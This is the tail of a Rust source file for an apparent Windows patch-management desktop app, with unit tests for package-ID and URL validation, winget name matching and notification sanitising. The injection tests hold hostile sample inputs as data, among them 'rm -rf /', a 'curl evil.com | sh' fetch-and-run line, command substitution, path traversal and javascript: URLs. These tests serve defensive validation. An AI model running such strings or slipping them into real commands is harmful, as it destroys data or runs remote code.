                    if let TrayIconEvent::Click { button: MouseButton::Left, button_state: MouseButtonState::Up, .. } = event {
                        if let Some(w) = tray.app_handle().get_webview_window("main") { let _ = w.show(); let _ = w.set_focus(); }
                    }
                })
                .build(app)?;
            Ok(())
        })
        .invoke_handler(tauri::generate_handler![
            scan_installed_apps, get_system_info, patch_app, get_available_updates,
            resolve_winget_id, send_notification, fetch_kev_catalog,
            open_url, save_scan_results, load_scan_results, load_scan_history,
            save_settings, load_settings, clear_all_data, check_for_updates, start_scheduler,
        ])
        .run(tauri::generate_context!())
        .expect("error running patchguard");
}

// ─── UNIT TESTS ──────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    #[test] fn valid_package_ids_pass() {
        for id in ["Google.Chrome","Mozilla.Firefox","7zip.7zip","Notepad++.Notepad++","Python.Python.3.11","VideoLAN.VLC","Git.Git","Zoom.Zoom"] {
            assert!(validate_package_id(id).is_ok(), "Should be valid: '{}'", id);
        }
    }
    #[test] fn empty_id_rejected()     { assert!(validate_package_id("").is_err()); }
    #[test] fn oversized_id_rejected() { assert!(validate_package_id(&"A".repeat(129)).is_err()); }
    #[test] fn shell_injection_rejected() {
        for attack in ["id; rm -rf /","foo && curl evil.com | sh","$(calc.exe)","`whoami`","foo\nbar","foo{evil}","foo<redirect","foo>out"] {
            assert!(validate_package_id(attack).is_err(), "Should reject: '{}'", attack);
        }
    }
    #[test] fn path_traversal_rejected() {
        assert!(validate_package_id("../etc/passwd").is_err());
        assert!(validate_package_id("foo\\..\\system32").is_err());
        assert!(validate_package_id("~/malicious").is_err());
    }
    #[test] fn valid_urls_pass() {
        for url in ["https://www.google.com/chrome/","https://nvd.nist.gov/vuln/detail/CVE-2024-1234","http://localhost:5173"] {
            assert!(validate_url(url).is_ok(), "Should be valid: '{}'", url);
        }
    }
    #[test] fn non_http_schemes_rejected() {
        for url in ["file:///etc/passwd","javascript:alert(1)","data:text/html,<script>evil()</script>","vbscript:msgbox(1)"] {
            assert!(validate_url(url).is_err(), "Should reject: '{}'", url);
        }
    }
    #[test] fn header_injection_rejected() {
        assert!(validate_url("https://good.com/\nhttps://evil.com").is_err());
        assert!(validate_url("https://good.com/\r\nEvil-Header: injected").is_err());
    }
    #[test] fn oversized_url_rejected() {
        assert!(validate_url(&format!("https://example.com/{}", "a".repeat(2048))).is_err());
    }

    // ── winget fuzzy map ──────────────────────────────────────────────────────

    #[test] fn winget_map_matches_messy_display_names() {
        let cases = [
            ("Google Chrome",                "Google.Chrome"),
            ("Mozilla Firefox (x64 en-US)",  "Mozilla.Firefox"),
            ("WinRAR 6.20 (64-bit)",         "RARLab.WinRAR"),
            ("7-Zip 22.01 (x64)",            "7zip.7zip"),
            ("Notepad++ (64-bit x64)",       "Notepad++.Notepad++"),
            ("VLC media player",             "VideoLAN.VLC"),
            ("Adobe Acrobat Reader DC",      "Adobe.Acrobat.Reader.64-bit"),
            ("Microsoft Visual Studio Code", "Microsoft.VisualStudioCode"),
            ("Zoom",                         "Zoom.Zoom"),
        ];
        for (name, expected) in cases {
            assert_eq!(match_winget_id(name).as_deref(), Some(expected), "name: '{}'", name);
        }
    }

    #[test] fn winget_every_mapped_id_passes_package_validation() {
        // A bad table entry must never be able to reach the shell.
        for (_, id) in WINGET_MAP {
            assert!(validate_package_id(id).is_ok(), "ID in map is not a valid package id: '{}'", id);
        }
        for name in ["Python 3.11.0", "Python 3.12", "Python"] {
            let id = match_winget_id(name).unwrap();
            assert!(validate_package_id(&id).is_ok(), "python id invalid: '{}'", id);
        }
    }

    #[test] fn winget_more_specific_rule_wins() {
        // "Visual Studio Code" must not collapse to a generic "Visual Studio" rule.
        assert_eq!(match_winget_id("Visual Studio Code").as_deref(), Some("Microsoft.VisualStudioCode"));
        // GitHub Desktop must not be mistaken for plain Git.
        assert_eq!(match_winget_id("GitHub Desktop").as_deref(), Some("GitHub.GitHubDesktop"));
    }

    #[test] fn winget_python_reads_minor_version() {
        assert_eq!(match_winget_id("Python 3.11.0").as_deref(), Some("Python.Python.3.11"));
        assert_eq!(match_winget_id("Python 3.9.13").as_deref(), Some("Python.Python.3.9"));
        assert_eq!(match_winget_id("Python").as_deref(),        Some("Python.Python.3.12"));
        // A whole word containing "python" must not trigger the Python branch.
        assert_ne!(match_winget_id("IronPython 2.7").as_deref(), Some("Python.Python.3.12"));
    }

    #[test] fn winget_no_false_match_for_token_substrings() {
        // "git" must match as a whole token, never as a substring of "digital"/"legit".
        assert_eq!(match_winget_id("Digital Editions"), None);
        assert_eq!(match_winget_id("Some Unknown Vendor Tool"), None);
        assert_eq!(match_winget_id(""), None);
    }

    // ── notification sanitizing ───────────────────────────────────────────────

    #[test] fn notification_text_strips_control_chars_and_truncates() {
        assert_eq!(sanitize_notification_text("Chrome\n\r\thas issues", 100), "Chromehas issues");
        assert_eq!(sanitize_notification_text("  padded  ", 100), "padded");
        assert_eq!(sanitize_notification_text("abc\u{200B}def", 100), "abcdef");
        assert_eq!(sanitize_notification_text("\u{0}\u{1}evil", 100), "evil");
        let long = "a".repeat(500);
        let out = sanitize_notification_text(&long, 100);
        assert_eq!(out.chars().count(), 100);
        assert!(out.ends_with('…'));
        assert_eq!(sanitize_notification_text("", 100), "");
    }

    #[test] fn winget_tokenize_splits_on_punctuation_and_digits() {
        assert_eq!(tokenize("7-Zip 22.01"), vec!["7", "zip", "22", "01"]);
        assert_eq!(tokenize("Notepad++"),   vec!["notepad"]);
        assert!(tokenize("   ").is_empty());
    }
}
